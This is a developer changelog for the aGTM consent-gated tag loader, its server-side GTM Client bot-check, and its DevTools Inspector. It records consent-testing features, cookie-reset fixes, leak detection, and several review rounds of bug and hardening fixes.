- **The drift warning names the values.** A count alone cannot be acted on
  without reproducing the request. The values come from the tenant's own filter
  service, not from the visitor, and the log is server-side — the whitelist
  exists to keep them out of the browser, which it still does. Capped at three.
- **A score just above 100 no longer vanishes.** Flooring before bounding keeps
  `100.4` as `100`; only a genuine `101` is rejected as a contract violation.
- The fourth way to end up without a verdict — check enabled, no URL configured
  — was entirely silent and now logs.
- **The sandbox linter was attacked, not just run.** Five bypasses got through
  it: `Array['isArray']`, the same with double quotes, `const pI = parseInt`, a
  variable key on the `in` operator, and `require("…")` with double quotes. All
  five are caught now. What a regex cannot see in principle — an arbitrary alias
  — is stated in the file rather than implied to be covered.
- **One rule was deliberately not added.** "No multi-line boolean chains" is in
  the project notes, but the attempt immediately flagged `hasRequiredConsent` —
  a three-line `||` chain that has been importing and running in a live
  container for months. That refutes the blanket rule, not the code; rewriting
  proven code to satisfy an unproven rule would be the wrong way round. The
  counterexample is documented where the rule would have gone.
- `test/run_cc.test.js` also leaked a consent_check stub — harmless today, same
  class as the leak that made a fresh clone red, closed anyway.

### Fixed — a third review round: the test gate itself was wrong

**`bun test` was order-dependent, and a fresh clone was red.** The new
`reader-snapshot` test replaced the global `aGTM` that `test/setup.js` installs
and never put it back, so every CMP suite that ran afterwards died on
`aGTM.f.objinit is not a function`. In a working tree with extra untracked files
the order happened to be benign; a clean checkout — CI, or a second machine —
failed 9 tests. Every "N tests green" claim from the two previous rounds was
therefore evidence only about one directory. The test restores what it borrows
now, and the fresh-clone run is part of the check.

The rest of this round:

- **`mark` could not be measured, and the instructions said it could.** A webGTM
  variable is only read when a tag fires, tags need GTM, and GTM needs consent —
  so every marked visitor who never answers the CMP contributes nothing to a
  browser-side count. The Client now writes a non-debug `warn` line for each bot
  it sees under `mark`, which is the only complete record; the browser count is
  a false-positive detector for humans, not a rate. The field help says so.
- **A vocabulary drift was silent.** Values outside the whitelist collapse to
  `other`, and nothing distinguished that from a legitimate value — so a new
  category at the service would have made the webGTM variable answer `regular`
  while every surface stayed green. The collapse is now counted per response and
  logged once. `other` is documented as a value integrators must branch on.
- **How well each table is backed is now written down.** `BOT_CATEGORIES` comes
  verbatim from the service spec; `suspicious` is inferred; four of the six
  `BOT_TYPES` were back-translated from a prose sentence and may not match the
  real identifiers. Claiming all of it was "the contract's vocabulary" was wrong.
- **A score above 100 is dropped, not clamped.** Clamping handed the most
  incriminating legal value to a broken response, and a rule like
  `score >= 80 → spam` would have acted on it.
- **`unknown` says which kind.** `reason` separates `no_answer`, `bad_answer` and
  `no_client_ip` — a filter outage and an unresolvable IP header call for
  different responses. `unknown` also left the band whitelist, so a service-sent
  value cannot masquerade as the Client's own outage marker.
- **The health check no longer lets `mark` hide an outage.** Checking the mode
  first made the outage and the `bot` verdict unreachable for exactly the setups
  that have the mode switched on. `mark` also dropped from `warn` to `na`: it
  runs for weeks by design, and weeks of WARN on every exported report wears the
  overall status out until someone skims past a real pre-consent leak.
- **The sandbox's language rules are linted.** `serve-paths.test.js` runs the
  real source, but in Node — which happily executes `try/catch`, `parseInt`,
  `Array.isArray` and `'k' in obj`, all of which the GTM server sandbox rejects.
  A review mutated each of them in and the suite stayed green. `sandbox-lint.test.js`
  closes that, and the `require()` names are checked against the known API list.
- `botState` moved back in front of `buildAndSend` (the previous fix had inverted
  that pair while repairing the other direction), the comment claiming the parser
  rejects *all* forward references was narrowed to the case that is actually
  proven, the three visibility fixes from the last round got the tests they were
  missing, and the compliance report's provenance note reached the JSON export.

### Fixed — a second review round on the entries above

- **`/aGTM.js` died on every synchronous serve path.** `buildAndSend` sat at the end of the
  file while each synchronous path reached it first — a forward reference to a `const`
  function expression, i.e. a temporal-dead-zone error, i.e. no response at all. It hit the
  default configuration of a freshly created tag (no Session API) and any visitor whose
  session uid could not be resolved (fingerprinting off, no cookie). Only the async path
  masked it, which is why it survived since the v1.5 session refactor. The function is now
  declared before its callers, and `test/sgtm/serve-paths.test.js` runs the real Client
  source against stubbed server APIs to keep every path honest — a test genre this repo
  did not have.
- **`mark` blocked after all when the client IP was missing.** That branch sent 403 without
  consulting the mode, making the field's own help text untrue for exactly the visitors
  whose IP header fails to resolve — an infrastructure problem turned into a hard outage,
  during the rollout step that is supposed to be safe.
- **The value whitelist is a whitelist of values, not only of keys.** The first attempt
  capped strings at 64 characters, which does not defend the case its own comment cited:
  `asn_spam:AS55967/Baidu/76ip` is 27 characters. `band`, `primarySignal`, `type` and
  `category` are now matched against the contract's vocabulary and collapse to `other`
  otherwise; `score` is clamped to 0–100 and floored. The lookup compares `=== 1` rather
  than testing truthiness, so `toString` and `constructor` cannot inherit past it.
- **The signals loop bounds the work, not just the output.** `{"length": 50000000}` passes
  the array duck-check and never grows the result, so the output cap alone would spin fifty
  million times — ~40 bytes of response body stalling `/aGTM.js`, and with it the GTM load,
  for every visitor.
- **A 5xx with a parseable body is an outage, not a clean visitor.** Only the transport-error
  path set `band: 'unknown'` before; the more common failure — the service answers, but with
  an error object — fell through to "no verdict", indistinguishable from "check disabled".
- **The Inspector stopped calling the `mark` mode a malfunction.** `isBot: true` under `mark`
  is the configured state; reporting it as a contradiction put a fault claim about a
  correctly configured system into the customer report. `band: 'unknown'` no longer renders
  as a green "unauffällig" either, and the mode surfaces as a chip and a health check, so a
  filter left in `mark` after a measurement does not stay invisible.
- The Session API counters are on the Sources API blacklist, so a Sources response carrying
  its own `created` can no longer overwrite the session record.

### Added — sGTM Client: bot-check verdict reaches the browser as `aGTM.d.bot`

The check used to read a single field, `isBot`, and discard the rest. The service also
reports `score`, `band`, `signals[]` and `primarySignal` for the ambiguous range that
never blocks by itself — deciding what to do with those is the tenant's job, and until
now the browser never saw them.

A non-blocked visitor now receives the verdict as `cfg.bot` → **`aGTM.d.bot`**, readable
in webGTM through a plain JS Variable:

```javascript
function() {
  var b = (window.aGTM && aGTM.d && aGTM.d.bot) || {};
  // Handle the non-verdict cases first: 'unknown' is a filter outage and
  // 'other' means the service vocabulary moved. Falling through to 'regular'
  // makes both look like a healthy day.
  if (b.band === 'unknown' || b.band === 'other') return b.band;
  if (b.band === 'bot') return 'bot';
  if (b.primarySignal === 'asn_spam') return 'spam';
  return 'regular';
}
```

It is its own top-level key rather than a field of `session`: the check runs before and
independently of the Session API, so a session outage must not drop it, and it must not
open the library's session preset gate.

The forwarded shape is a **whitelist**, the opposite of the Sources API capture, which
blacklists known keys and passes the rest. This payload is readable by every script on the
page, so a field the service adds later must be opted in by a code change instead of
leaking on the next API deploy. Forwarded are `isBot`, `score`, `band`, `primarySignal`
and `signals[]` reduced to `{type, category, score, confirmed}`, capped at 10 entries.

**`signals[].detail` stays server-side.** For the ASN-reputation signal it carries
tenant-wide aggregates about *other* visitors' traffic — ASN number and org, unique-IP
and request counts, window counts. That is not something every script on the page should
be able to read.

### Added — sGTM Client: Session API counters reach the browser

`aGTM.d.session` carried `uid`/`sid`/`ret`/`sst`/`vct`/`ga4sid`/`muidga4` and dropped the
rest of the record. `created`, `lastInteraction`, `pvCount`, `eventCount` and
`sessionCount` now come through under their API names, so webGTM can read them without
depending on a page-local `se_data` object.

`counter` is not repeated — it already ships as `vct`, its aGTM name since v1.0.
`customerId`/`user` are dropped as redundant (the tenant is configured, `user` is `uid`).

Note the field that has been quietly misleading: **`vct` counts requests within the current
session, not visits.** The visit count is `sessionCount` (observed live: `vct` 49 vs.
`sessionCount` 56 on the same session). `ret`/`vct` keep their meaning regardless, because `ret` gates the
server-side consent auto-denial and redefining it would move a live consent gate.

`README-for-Integrators.md` documented a session field named `counter`, which the client
has never emitted; the table now lists the fields that actually arrive.

### Changed — aGTM Inspector: the Simulation tab does not offer a `declare` push

The Google Consent Mode box briefly offered a third verb next to `update` and `default`.
It never shipped in a release, and it is gone again: a `declare` pushed from the page
does nothing, while the box reported a success.

The verb was checked against Google's shipped code rather than its documentation. The
consent-command dispatcher is byte-identical in `gtm.js` (of a real container) and
`gtag.js`:

```js
d==="default" ? So(e) : d==="update" ? Uo(e,c) : d==="declare" && b.fromContainerExecution && Ro(e)
```

`default` and `update` run unconditionally; `declare` runs only when the message carries
`fromContainerExecution` — the flag the container stamps on its own enqueued messages,
and which the same line uses one clause earlier as precisely the page-vs-container
discriminator. An ordinary page push carries no flag, so its `declare` is dropped
without a trace. The flag is not strictly unforgeable, but faking it would also switch on
Google's container-execution model handling and silence its page-push diagnostics — a
tool built to *observe* the page must not lie to the tag about where a message came from.
In practice the verb belongs to Google's own and whitelisted CMP/vendor templates, which
reach it through the internal API `internal.declareConsentState` that custom templates
cannot `require()`.

A button that cannot take effect while reporting success is the failure mode this tab
exists to avoid. The mode row now explains the verb's absence, otherwise the next reader
takes it for an oversight and adds the dead button back.

**Nothing changes on the read side.** `declare` is still captured by the reader from
`google_tag_data.ics`; the **Consent** tab keeps its `declare` column and its `declare`
step row, and the verb still sits last in the precedence
`update > default > implicit > declare` — a CMP template that sets one is worth seeing.

### Changed — GTM template "Consent Mode": two dead requires removed, permissions narrowed (1.4 → 1.5)

The systemic least-privilege sweep further down this release checked for unused
identifiers, but not for ones whose only use is commented out — so two survived it:

- `require('createQueue')('dataLayer')`, called only in a commented-out line that
  `callInWindow('aGTM.f.fire', …)` had replaced;
- `require('makeTableMap')`, never used at all.

The first was not merely dead code. `createQueue` demands `access_globals` **readwrite**
on its path, so the tag held read and write on the global `dataLayer` for a call it never
made. That entry is gone from `access_globals`; the eight that remain each have an active
user. `write_data_layer` stays — that is the permission `gtagSet` requires for
`url_passthrough` / `ads_data_redaction`, and its `keyPatterns` cover exactly those two.

No behaviour change: the consent signals still go out through the `setDefaultConsentState`
/ `updateConsentState` template APIs. Re-import the template to pick up the narrower
permission set; GTM will show the difference as a permission diff.

### Fixed — aGTM Inspector: cookie reset missed Consentmanager

The Simulation tab's cookie reset matches cookie names by substring, and the shipped
pattern list carried `cmpsettings` — which does not match Consentmanager's actual names
(`__cmpconsent<id>`, `__cmpccu<id>`). On a Consentmanager site the reset therefore cleared
nothing while still reporting success, so a first-visit re-test silently kept the old
consent.

The list now leads with the `__cmp` prefix (covering the whole family) plus entries for
Complianz, CookieYes, Didomi, Osano, Termly, Orestbida, Matomo, Shopify and `_tpf` —
aGTM's own user-id cookie, which the `aGTM`/`agtm` fragments do not match either. A stored
pattern list that is byte-identical to a previous default is lifted to the current one, so
users who never edited the field get the fix. A run that matches nothing now says so
instead of reporting plain success.

Cookie patterns now support `*` as a wildcard, so a pattern can be anchored — `__cmp*`
(starts with), `*consent` (ends with), `*` (everything). A plain fragment keeps matching
as a substring, and regex metacharacters in a pattern stay literal. The effect panel
names the removed cookies instead of only counting them, and a "restore the default
list" link appears whenever the field differs from the shipped patterns — an edited
field is never migrated automatically, so this is the way back.

**The reset now also runs inside the CMP's own frame.** A CMP such as Consentmanager
keeps a second copy of the consent state in its own iframe origin — cookies on
`.consentmanager.net` plus that origin's `localStorage` — which the page cannot touch
under the same-origin policy, and which restores consent on the next load, making a
first-visit test impossible.

A first attempt to reach it through `inspectedWindow.eval({frameURL})` was built and
removed again, because it passed **origins**: that option resolves a frame by an exact
match against the frame's committed **document URL**, so an origin resolves to nothing
(`there is no frame with URL …`), and the candidates were drawn from every loaded
resource — mostly hosts that are no frames at all, one console error each.

Both halves are fixed now. Candidates come from `getResources()` filtered to the
**document-typed** entries, which are precisely the frame documents (main frame plus
every sub-frame, cross-origin ones included), so `frameURL` gets a URL it can resolve.
The same patterns are then cleared in each foreign frame first — never with the reload,
which is the top frame's job — and the effect line reports that pass **per host**: what
was removed, or which frame refused and why. Nothing in this needs a Chrome permission:
DevTools gates frame evaluation on schemes, `chrome://`, Web-Store and enterprise-policy
hosts, not on the extension's `host_permissions`, so the extension still declares none.
The pass is a best-effort extra behind a 1.2 s watchdog — it can delay the top-frame
reset by at most that, never prevent it — and can be switched off. Because it writes into
third-party origins it obeys the same write-mode gate as every other action, and it is
skipped entirely when the pattern field is empty: "delete every cookie" is a reasonable
thing to ask for on your own domain and an unreasonable one to do to an embedded payment,
SSO or chat widget. The effect line reports the pass per host — what went, which frame
refused and why, which had not answered inside the time limit — independently of how the
top-frame call ended, and points at an **incognito window** whenever the CMP's copy may
have survived.

A review pass then found the reset was still missing state it should have cleared. Its
pattern list did not cover **`_TPU`**, the sGTM Client's own user-id cookie — so on a
Client-served site the cookie survived, the next `/aGTM.js` resolved the user, the stored
consent came back as `cfg.session.consent` and GTM injected with no banner: a "first
visit" that never was one. Nor did it cover the `localStorage` keys four bundled adapters
actually read (`consent` for Matomo and JTL, `consentPermission` for Tramino,
`perspective.tracking-preferences.<id>`), so on those CMPs the banner stayed away and the
blame fell on the CMP's own origin. Both are in the shipped list now, which is checked by
tests on both sides: every name aGTM's own adapters read must match, and session/login
cookies (`PHPSESSID`, `auth_token`, `csrftoken`, …) must not.

The expiry grid now also covers **every path prefix**, not just `/` and the current path —
a cookie scoped to `/de/` was unreachable from `/de/produkt/42`. And the message about
what survived was wrong in principle: it blamed `HttpOnly`, which cannot be the cause,
because an `HttpOnly` cookie never appears in `document.cookie` and so never enters the
list in the first place. A survivor is scoped to a domain or path the grid missed, and
that is what it now says.

Two follow-ups from the first live run, where the CMP frame's `localStorage` was cleared
but its two cookies stayed: a CMP's own cookies are **cross-site** cookies
(`SameSite=None; Secure`), and inside its third-party frame Chrome rejects a
`document.cookie` write that would default to `SameSite=Lax` — so the expiry never
landed. Every expiry is now written twice, bare and with `SameSite=None; Secure`
(neither attribute is part of a cookie's identity, so the extra write is harmless
elsewhere and simply rejected over http). And the reset no longer *claims* a deletion:
it re-reads the jar afterwards and reports only what is verifiably gone, naming what
stayed behind — typically `HttpOnly`, which JavaScript cannot remove at all.

The result of a reset also survives the reload it triggers. It used to be shown ~80 ms
before the page reloaded, so the most useful feedback — which cookies actually went —
was gone before it could be read.

The effect panel is now pinned while scrolling. It sits at the top of the Simulation
tab while the buttons reach far below it, so an action's result was reported off-screen
— which reads exactly like nothing having happened.

Buttons that are disabled because write-mode is off now explain themselves on hover. A disabled button swallows the click silently, so "I clicked and nothing happened" was the only feedback — and since write-mode resets to off on every panel open, that is the normal state right after reloading the extension.

### Added — aGTM Inspector: exception details in the network list

An `exception` hit now shows its **type and message directly in the list row**. The event
name alone (`exception`) says nothing; the payload is the whole point. The values are read
from whichever carrier the hit uses — GA4 query string (`ep.type`/`ep.text`), GA4 POST body,
or a decoded aEvents payload — URL-decoded, truncated for the row, with the full message on
hover. Rows that are not exceptions are unchanged.

### Changed — aGTM Inspector: query-string values are URL-decoded

The expanded **Query-String** section of a network row showed the raw HAR values, so a
GA4 hit read `Uncaught%20ReferenceError%3A%20Fancybox%20is%20not%20defined` and a vendor
ID list read `%2C50%2C39%2C511`. The chip preview on the row above already decoded (it
goes through `URL.searchParams`), so the two views of the same request disagreed.

Values are now decoded for display, one level deep and defensively: each value is decoded
on its own, and one that is not valid percent-encoding — `100%`, `%ZZ` — keeps its raw
form instead of throwing and taking the row with it. `+` is left alone (that is
form-encoding, and in a GA4 query string a literal plus is more likely to be data than a
space). The section header reports how many values were decoded, and how many were
**double-encoded** — that case is surfaced rather than unwrapped further, because it is
normally a real tagging bug worth seeing.

### Fixed — aGTM Inspector: pre-consent leak false positives

The Netzwerk tab flagged `gtm.js`/`gtag.js` as pre-consent leaks on pages where consent
was already in place — reported from a live site, and wrong: aGTM injects GTM only after
`gtmConsent` is true, so a container load it performed cannot predate the decision.

Two things combined. The `preConsent` stamp is taken when a request is captured, against
the last polled snapshot (700 ms), so everything in the window between the real decision
and the next poll gets stamped. That is unavoidable — the reconcile is what corrects it.
But the reconcile compared each request against `consentTs`, which the reader computes as
the **last** consent event, and the library's 2 s CMP poll keeps pushing that forward. A
request that fired 200 ms after the decision was therefore measured against a timestamp
minutes later, the reconcile could never fire, and the stamp stuck for good.

The reconcile now anchors on the **consent moment** — the same value the Consent-Timeline
uses (`aGTM.l` consent milestone → first consent event → GTM injection). The Consent-
Timeline was moved off `consentTs` for exactly this reason in an earlier round; the leak
path was missed then. The comparison also uses each request's **start** time (finish time
minus its duration), so a slow request that left before the decision is no longer cleared
by finishing after it. With no usable anchor the stamp stands, so the check never goes
quietly green.

This also corrects the Health-Score and the Compliance-Report, which both derive from the
same leak list and could show a false red for a customer.

A fresh stamp for which no consent anchor is known yet is treated as **undecided** for two
poll intervals rather than as a leak. The stamp is taken when a request is captured, but
the anchor only appears in a later snapshot, so without that grace period the banner
flashed red on every page load before the reconcile caught up. A leak on a page where
consent never arrives is still reported once the window passes — only the flash is gone,
never a finding.

### Added — aGTM Inspector: Consent Mode push covers `default`

The Simulation tab's **Google Consent Mode push** box could only send
`gtag('consent','update',…)`. It now offers `update` and `default`, plus the two fields
that exist only on `default`: `wait_for_update` (ms) and
`region` (comma-separated).

The point of the addition is the **timing guard**: `default` is only read
while the Google tag has not yet evaluated consent, so pushing it afterwards changes
nothing. The box now detects that state (via `google_tag_data.ics`, or `aGTM.d.init` on
an aGTM page) and **refuses the push with a reason** instead of reporting a success that
did not happen. On a typical aGTM page the window is genuinely open until consent is
given — which is what makes a `default` push useful in the first place. A "trotzdem
pushen" checkbox overrides the guard for deliberate experiments and the effect panel
then marks the push as ineffective; `update` is never guarded.

An **Ist-Zustand** line above the checkboxes now shows the effective per-category state
*and its origin* (`update` > `default` > `implicit` > `declare`), refreshed with the
poll, so a push has a visible before/after. This also covers the **implicit** state,
which cannot be pushed at all: it is what Google assumes when no `default` ever arrived,
so the Inspector reports it rather than pretending there is a button for it. The
precedence rule moved into `consentsignals.js` and is now shared with the Consent tab's
flow table, so the two views can no longer disagree about the effective state.

Hardened after a three-reviewer round:

- The status line and the in-page guard now read the **same** signals. Previously the
  line judged the window open/closed by the ics *entries* alone, so on every consent
  grant — and on any page without aGTM — it advertised an open window while the guard
  refused the push.
- `reader.js` reads the Consent Mode state **before** the aGTM gate, so the GCM box
  works on pages without aGTM, which is exactly what it advertises. Still read-only,
  still no permissions.
- The guard also checks `window.google_tag_manager`: `aGTM.d.init` misses the paths
  that load GTM without it (`noConsent` containers, the Simulation tab's own container
  override). The refusal message now names the signal that actually fired.
- A refused push no longer touches the page at all (it used to create `window.dataLayer`
  as a side effect of being rejected).
- An unparsable `wait_for_update` is flagged at the field instead of being dropped
  silently while the push still reports OK.

### Added — aGTM Inspector: Simulation tab (opt-in write channel)

A new **Simulation tab** turns the otherwise read-only Inspector into a flow driver
— for testing an integration without clicking a real cookie banner. It can:

- **Simulate a consent decision** with granular control: toggle exactly which
  **purposes / services / vendors** are granted, each with an **ID field** and a
  per-group **"IDs" toggle** to express consent by ID instead of name (pre-filled
  from `gtmPurposes`/`gtmServices`/`gtmVendors` so you see what GTM actually
  requires), **persisted per host** and saveable as **named presets**. Grant
  installs a temporary `aGTM.f.consent_check` and calls `aGTM.f.run_cc('update')`,
  so the genuine reset → check → `chelp` → `gtmConsent` → `inject` → replay path runs.
- **Deny / reset**, **mock the CMP** (persistent `consent_check` stub, restorable
  via a backup under `aGTM.f.__inspOrigCC`), **fire an event** (`aGTM.f.fire` with
  editable JSON + `_noConsent`/`_noDLPush`/`_post` flags + recent-event history),
  and **force GTM injection**. A live effect panel shows the resulting
  `gtmConsent` / injection / dataLayer state.
- **Integration management** for demo/prospect work: **block** an existing aGTM
  integration (neutralise its loaders + `consent_check`, reversibly) — a **persisted
  per-host checkbox** that, while write-mode is on, re-applies once after a page reload
  (`reader.js` exposes the block state read-only) — and **inject** a pasted aGTM
  integration snippet (also persisted per host) into a page that has no aGTM yet (runs
  at global scope via a `<script>` element; the box renders even when `window.aGTM` is
  absent).

### Added — aGTM Inspector: Simulation tab extra features

Four further tools on the Simulation tab (same opt-in Write-Modus gate, persisted per
host, ES5-safe injected builders, unit-tested):

- **Google Consent Mode push** — a `gtag('consent',<verb>,{…})` straight into the
  dataLayer (initially `update` only; `default` was added later — see the entry above)
  (a genuine `arguments` object, as `gtag()` pushes) to test GCM signals
  **independently of aGTM**; one checkbox per canonical signal.
- **Cookie reset + reload** — expire cookies whose name matches a pattern (across the
  path × parent-domain grid), optionally clear matching `localStorage`, then optionally
  reload — the true first-visit re-test. Empty pattern field = match every cookie (and,
  with "clear localStorage", the entire localStorage).
- **Scenario runner** — one click runs **deny → fire (queue) → grant (inject + replay)**
  and reports the fired/queued counts. The replay needs GTM not yet injected (aGTM's
  inject-once guard); an already-injected page is flagged, not silently orphaned.
  Mirrors the v1.6 roadmap's scenario runner.
- **Consent-store POST test** — blanks `aGTM.d.consent_hash` and calls
  `run_cc('update')` so the genuine `aGTM.f.xsend()` POST to `consent_store_url`
  (`/aGTMconsent`) fires; disabled with a hint when no `consent_store_url` is set.

See `devtools-extension/README.md` → *Simulation & the write channel → Extra features*.

### Fixed — aGTM Inspector: Simulation tab (three-critic QA sweep)

A full adversarial review (correctness · security/ES5 · tests/docs) of the whole
Simulation tab. No P0/P1; the substantive fixes:

- **"Force GTM injection" now genuinely forces.** `aGTM.f.inject()` is consent-gated
  (no-op unless `hasResponse`, loads only on `gtmConsent`), so the button was a silent
  no-op that still reported "OK". It now calls `aGTM.f.initGTM(false)` directly (loads
  every container regardless of consent) and marks `aGTM.d.init` — falling back to
  `inject()` only on a pre-`initGTM` library, and surfacing the consent-gate rejection
  instead of a false OK.
- **Block ↔ consent-mock backup no longer collide.** A Block → Grant → Unblock → Restore
  sequence used to strand a permanent deny-noop in `consent_check`; the grant stub now
  backs up the real check from the block backup when a block is active.
- **Scenario "queued" count is a delta**, no longer inflated by a pre-existing
  pre-consent backlog in `aGTM.d.f`.
- Test/docs hardening: the consent-store test now guards the load-bearing hash-blank,
  the cookie-grid test verifies the actual host-only/dotted-parent domain writes, the
  panel smoke test asserts all four extra boxes render, and the destructive
  empty-pattern + clear-localStorage combination is documented.

### Changed — aGTM Inspector: Simulation tab reorganised + GTM container override

Clarity pass after the tab grew to a dozen stacked boxes:

- **Four labelled section groups** — Consent · Events · GTM & Integration · Umgebung —
  under a pinned write-toggle + live-effect panel, instead of one flat stack.
- **"CMP mock" box folded into Consent.** Grant already installs a persistent
  `consent_check` stub (= mocks the CMP), so the separate box was redundant; **Restore**
  (undo the stub without wiping consent) now sits next to Deny/Reset. `buildCmpMockCode`
  removed.
- **New: load a different GTM container** (`buildLoadContainerCode`). Injects one or more
  container IDs directly via `aGTM.f.gtm_load`, independent of consent and of the
  integration config — point a live page at a staging/demo container without editing the
  real config (pairs with "block existing integration"). Does not touch *other* configured
  containers' load state.

### Changed — aGTM Inspector: GTM tab folded into Diagnose

The standalone **GTM tab** was removed; its injection status, container table and
injected-`<script>`-tag proof now render as a **card block at the bottom of the
Diagnose tab** (`gtmCardsHtml()`). A dedicated tab wasn't worth it.

**Posture:** this is the one write-enabled tab. It uses the **same**
`inspectedWindow.eval` bridge as the read-only reader (so **no new manifest
permission**), but writes only through a separate `sim.js` channel — and only
after a per-session **Write-Modus** toggle is switched on (**default off**, never
persisted). `reader.js` stays a pure reader. The mutating code builders are ES5-safe
and unit-tested (`test/devtools/sim.test.js`). See
`devtools-extension/README.md` → *Simulation & the write channel*.

### Fixed — bot-check payload now uses URL-safe Base64 (base64url)

The sGTM Client's optional bot check appends a Base64-encoded `{UserAgent,
ClientIP}` JSON object to the configured bot-check URL as a **path segment**.
Standard Base64 can contain `+` and `/`; the `/` spawns spurious path segments
(and `+` decodes to a space), corrupting the request. The payload is now encoded
as **base64url** (`+` → `-`, `/` → `_`) via a single-line `.split().join()` chain
(sandbox-safe). Applied identically to `sgtmClient/template.tpl` and
`sgtmClient/src/…`; the field help documents the encoding. **The bot-check
service must decode base64url accordingly.**

### Added — aGTM Inspector: Diagnose tab (Health-Score · Consent-Timeline · Compliance-Report)

A new **read-only Diagnose tab** (now the default tab) bundles three at-a-glance
diagnostics, all off the ES5/`build.sh` path with no new manifest permissions:

- **Health-Score** — a pass/warn/fail traffic-light aggregating the known failure
  modes (consent mechanism present, consent recognised, GTM injected, pre-consent
  leaks, config traps) into one readout plus a per-check list. Missing consent
  mechanism or a pre-consent leak turns the overall score red.
- **Consent-Timeline** — a ms-stamped waterfall (page load → `config()` → CMP
  decision → GTM inject → first tag fire) resolved from `aGTM.l` log ids,
  `aGTM.d.dl` event timestamps and the network capture, anchored to a new
  read-only `navStart` (`performance.timing.navigationStart`) in `reader.js`.
  Bars are **colour-coded per milestone** (mostly panel-palette vars, plus two
  dedicated mid-tone hues for inject/firstTag that read on both themes); a first
  tag fire landing **before** the CMP-decision marker is painted **red** with a
  "⚠ vor Consent" flag — a pre-consent leak surfaced right on the timeline. Below
  the waterfall a **"Wartet aktuell auf"** block (pulsing indicator, honoured by
  `prefers-reduced-motion`) shows the lifecycle milestones aGTM is still blocked on
  and the events that will unblock them: the CMP decision with its expected
  `consent_events` triggers, GTM injection (consent granted but no container in the
  DOM yet), the queued events waiting to replay after consent, and a still-polling
  DL-Repeat gate (now with the concrete awaited gate spec — see the library note below).

### Added — DL-Repeat exposes its awaited gate spec (`aGTM.d.dlrepeatGate`)

`aGTM.f.dlrepeat` now records the configured `gateEvents` string on
`aGTM.d.dlrepeatGate` while it is polling for the gate — one line, so the aGTM
Inspector's "waiting on" view can name the exact event(s) the late-enrichment
replay is blocked on (previously it could only say "a gate event"). Minified
cost: +37 bytes (well within the size budget). No behaviour change.
- **Compliance-Report** — a one-click shareable snapshot (Markdown/JSON to
  clipboard, or `.md` download) from leaks + consent flow + config traps +
  `consent_check` status, for the consulting/hand-off scenario.
- **Session & IDs** — the current session-id / user-id / CRM `user_id` with a
  first-observed timestamp, **plus a live change history**: the panel diffs the ids
  on every poll and logs each change (from → to, timestamped), so the v1.5 F→C
  user-id promote (fingerprint `F.…` → stable cookie `C.…` after consent) is
  visible as it happens. The history is **persisted per host** via `localStorage`
  (survives a panel close / DevTools reopen; no cross-site mixing). The Session-API
  payload delivered on the `/aGTM.js` request is surfaced as a **KPI stat-tile row**
  with smart derivations — returning-visitor vs first-visit (from `sessionCount`),
  events-per-pageview engagement, and a **live session age** from the authentic
  server `created` timestamp — with a clear caveat that the counters are a
  **page-load snapshot** (they don't advance during the page; only the age is live).
  The counters are read from `aGTM.d.session`, **falling back to `window.se_data`**
  (some sites currently expose them only there; a source note flags
  the fallback). When neither carries the known fields, the card lists the numeric
  fields that *do* exist in `aGTM.d.session`, so a differently-named payload is visible.

The aggregation lives in a new pure `diagnose.js` (browser global + node-require,
like `netclassify.js`) and is unit-tested (`test/devtools/diagnose.test.js` +
panel smoke coverage). The config-trap and pre-consent-leak logic is now shared
between the Config/Network tabs and the Diagnose tab (no duplication).

**Critic round (F-70…F-73):** the leak health-check no longer reports a false
green when the pre-consent window was not observed — a clean "pass" now requires
that a navigation was witnessed or the capture began at page load, otherwise it
stays N/A (a captured leak is always a fail). The Consent-Timeline anchors its
"CMP decision" marker to the *first* consent completion (log `m3`/`m2`) so a later
re-consent can't sort it behind "GTM injected"; network-derived markers use the
request start (finished ts − duration) instead of the finish time; and the
"since page load" label/anchor is now conditional (falls back to "first marker"
when `navStart` is unavailable). The lifecycle-milestone timestamps (config / CMP
decision / GTM inject / pending) are now taken from a new read-only `logMilestones`
the reader computes over the **full, uncapped `aGTM.l`** (first occurrence) — not the
panel's `tail(l,100)`, whose "first m3" wandered forward once the 2s consent poll grew
the log past 100 entries (especially with the tab backgrounded), stretching the bar to
tens of seconds. Fallback for a decision with no log entry is `consentFirstTs` (first
consent event in `aGTM.d.dl`), never `consentTs` (the last one). Andi 2026-07-26.

### Added — aGTM Inspector: consent fingerprint in the list view · library size-budget guard (＋ critic round 2)

- **Consent fingerprint in the list view**: gcs/gcd requests now show a compact per-category
  granted/denied/unset pill cluster (green/red/grey) inline in the Network list — scan a whole
  request list and see what each hit was allowed to do without expanding. The same fingerprint
  appears on dataLayer `gtag('consent',…)` command rows. gcd (4 signals) is preferred over gcs
  (2) when both are present.
- **Library size-budget guard** (`test/size-budget.test.js`): `bun test` now fails if
  `aGTM.min.js` exceeds a deliberate raw/gzip ceiling — enforcing aGTM's "stay lean, not a
  monster like GTM" goal automatically. A real increase requires a conscious budget bump (the
  paper trail). Current: raw 35 932 B / gzip 10 815 B; budget 37 000 / 11 300.
- **Critic round 2 fixes**: the F-64 event-table expand key used the *display* index, which for
  the reverse-ordered dispatched-events list shifted on every new event and collapsed open rows
  — now a stable natural-order ordinal. Reader clones `dl`/`queue` per entry via `safeObj` (a
  fired event carrying a DOM ref no longer fails the whole snapshot). The pre-consent leak stamp
  is reconciled at render time against `consentTs`, so a tracker that legitimately fired right
  after "Accept" (before the next 700 ms poll) is no longer flagged. Leak banner notes its count
  is filter-independent.

### Added — aGTM Inspector: pre-consent leak detector + gcs/gcd decode (＋ critic-round fixes F-56…F-66)

- **Pre-consent leak detector** (Network tab): every captured request is stamped with whether
  aGTM had consent (`gtmConsent`) *at capture time*. A tracking/marketing hit — Google tags
  (gtm.js/gtag.js/GA collect) **or** a known third-party pixel (Meta, TikTok, Microsoft UET,
  Clarity, LinkedIn, Pinterest, Criteo, Snap, X/Twitter, DoubleClick, …) — that fired while
  consent was still `false` raises a red **Pre-Consent-Leak** banner (grouped by vendor) plus a
  per-row `⚠ pre-consent` badge. aGTM's own infra (`/aGTM.js`, `/aGTMconsent`, sources, sGTM SW)
  is never flagged. The classifier lives in `netclassify.js` (`trackerInfo`/`trackingHit`) and is
  unit-tested.
- **Google Consent Mode signal decode (gcs/gcd)**: the network detail now decodes the `gcs`
  (classic `G1<ad_storage><analytics_storage>`) and `gcd` (Consent Mode v2, four signals
  ad_storage/analytics_storage/ad_user_data/ad_personalization) parameters into per-category
  granted/denied chips, with the raw code shown for verification. Unknown gcd letters are
  surfaced raw (never a fabricated state). Decoder lives in a new pure module `consentsignals.js`
  (unit-tested); spec verified against public Consent-Mode-v2 documentation.
